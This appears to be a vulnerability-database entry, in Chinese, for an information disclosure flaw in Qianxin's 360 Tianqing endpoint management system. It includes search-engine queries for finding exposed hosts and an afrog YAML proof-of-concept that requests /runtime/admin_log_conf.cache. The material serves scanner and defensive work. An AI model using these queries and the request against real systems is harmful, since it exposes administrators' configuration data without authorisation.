---
title: 'qianxin-360tianqing-adminlogconf-disclosure: 360新天擎终端安全管理系统信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: 奇安信
product: 360天擎
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-360tianqing-adminlogconf-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/EvhdFzGmItn7g_RTQljkhGJAsRUNw6Vwz5W7ovwhjIwoK6E7wdXxA66i-cqHY_yVxKWKtsI-NNZsKcDPN3_CKzwYWT5MCZoRJsFXi946Y5xq8T_hmjNOCP_ktbj9WSTZu97bUe5ug16kJl1obCb-Uw-1AsNkCKfIT2xHFARB
references:
- https://github.com/adminlove520/pocWiki/blob/main/360%20%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-593-1-1.html
- https://github.com/zan8in/pocwiki/blob/main/360_%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
---

# qianxin-360tianqing-adminlogconf-disclosure: 360新天擎终端安全管理系统信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EvhdFzGmItn7g_RTQljkhGJAsRUNw6Vwz5W7ovwhjIwoK6E7wdXxA66i-cqHY_yVxKWKtsI-NNZsKcDPN3_CKzwYWT5MCZoRJsFXi946Y5xq8T_hmjNOCP_ktbj9WSTZu97bUe5ug16kJl1obCb-Uw-1AsNkCKfIT2xHFARB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：360天擎
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="360新天擎"hunter: web.title="360新天擎"zoomeye: app:"Tianqing terminal management"

## PoC

```yaml
id: qianxin-360tianqing-adminlogconf-disclosure

info:
  name: 360新天擎终端安全管理系统信息泄露漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: title="360新天擎"
    hunter: web.title="360新天擎"
    zoomeye: app:"Tianqing terminal management"
  reference:
    - https://mp.weixin.qq.com/s/_Hoi_ESDEEIL81RY37nDcQ
  tags: qianxin,360tianqing,disclosure
  created: 2023/11/21

rules:
  r0:
    request:
      method: GET
      path: /runtime/admin_log_conf.cache
    expression: response.status == 200 && response.body.bcontains(b's:12:"/login/login"')
expression: r0()
```

独立文件：[`pocs/2025/2025_qianxin-360tianqing-adminlogconf-disclosure-360新天擎终端安全管理系统信息泄露漏洞.yaml`](../../pocs/2025/2025_qianxin-360tianqing-adminlogconf-disclosure-360新天擎终端安全管理系统信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/qianxin-360tianqing-adminlogconf-disclosure.yaml
- https://github.com/adminlove520/pocWiki/blob/main/360%20%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-593-1-1.html
- https://github.com/zan8in/pocwiki/blob/main/360_%E6%96%B0%E5%A4%A9%E6%93%8E%E7%BB%88%E7%AB%AF%E5%AE%89%E5%85%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
